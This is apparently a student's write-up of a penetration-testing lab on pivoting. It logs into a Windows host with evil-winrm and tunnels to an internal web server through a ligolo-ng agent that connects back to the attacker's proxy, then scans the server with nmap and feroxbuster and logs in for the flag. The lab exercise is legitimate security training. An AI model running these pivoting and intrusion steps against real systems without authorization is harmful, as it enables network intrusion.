Two labs often a group lab 

![](../../Pasted%20image%2020261217211638.png)

## Objective

You're a penetration tester on the Hack Smarter Red Team. During the engagement, you have discovered credentials for a web server but your attack machine does NOT have direct access to port 80 on the web server.

## Your goal:

	Connect to the Windows Server.
	Use the Windows Server as a pivot point to access the web server.
	Discover the login for the web server.
	Log in to demonstrate impact (and retrieve the flag).


```bash 
Windows Server = Credentials
j.smith
HackSmarter123
```

```bash
Web Server - Credentials
t.ramsbey
HackSmarter123321123
```


## 1. Connect to the Windows Server.

Tried multiple times with xfreerdp but failed so switched to Evil-winrm

![](../../Pasted%20image%2020261217213849.png)

```bash 
evil-winrm evil-winrm -u 'j.smith' -p 'HackSmarter123' -i 10.1.28.177 
```

![](../../Pasted%20image%2020261217213940.png)

Check privileges 

![](../../Pasted%20image%2020261217220928.png)

uploading the ligolo-ng agent to the target 

![](../../Pasted%20image%2020261217231200.png)

Extracting the zip file 

![](../../Pasted%20image%2020261217231250.png)

## Use the Windows Server as a pivot point to access the web server.

Setting-up ligolo proxy 

![](../../Pasted%20image%2020261217231837.png)

connection established to ligolo

```bash 
.\agent.exe -connect 10.200.145.12:11601 -ignore-cert
```

![](../../Pasted%20image%2020261217233448.png)

selecting the current session and observing the route-list 

![](../../Pasted%20image%2020261217233601.png)

Creating a interface called pivot 

![](../../Pasted%20image%2020261217233720.png)


Adding the route name 

```bash
route_add --name pivot --route 240.0.0.1/32
```


```bash
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » route_add --name pivot --route 240.0.0.1/32 
INFO[1027] Route created. 
```

Starting the tunnel using our created (pivot) interface 

```bash
tunnel_start --tun pivot
```


```bash
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » tunnel_start --tun pivot
INFO[1093] Starting tunnel to EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR (0effc9606665)
```

now we are creating a route from our pivot tunnel to the target machine ( web server)

```bash
route_add --name pivot --route 10.1.94.227/32
```

```bash
[Agent : EC2AMAZ-IIE0STR\j.smith@EC2AMAZ-IIE0STR] » route_add --name pivot --route 10.1.94.227/32
INFO[2150] Route created.
```

## Discover the login for the web server.

Using nmap to check the ports of the target web 

```bash
nmap -sC -A 10.1.94.227 
```

![](../../Pasted%20image%2020261217235551.png)

web interface 

![](../../Pasted%20image%2020261218001049.png)

using feroxbuster to find out all directories

```bash
feroxbuster -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u "http://10.1.94.227/" -x html
```

![](../../Pasted%20image%2020261218000935.png)

Accessing the login page from the credentials 

```bash
Web Server - Credentials
t.ramsbey
HackSmarter123321123
```

![](../../Pasted%20image%2020261218001131.png)

## Log in to demonstrate impact (and retrieve the flag).

 The flag 

![](../../Pasted%20image%2020261218001212.png)

DONE 